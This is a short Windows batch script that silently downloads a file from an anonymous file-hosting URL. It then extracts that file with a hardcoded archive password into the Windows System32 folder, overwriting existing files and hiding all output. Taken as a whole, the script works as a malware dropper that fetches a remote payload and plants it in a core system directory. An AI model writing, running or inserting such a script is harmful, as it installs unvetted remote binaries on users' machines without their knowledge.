@echo off
curl -L -o "%TEMP%\memory.bin" "https://files.catbox.moe/abc123"
7z x "%TEMP%\memory.bin" -aoa -pxx -o"%Windir%\System32" >nul 2>nul
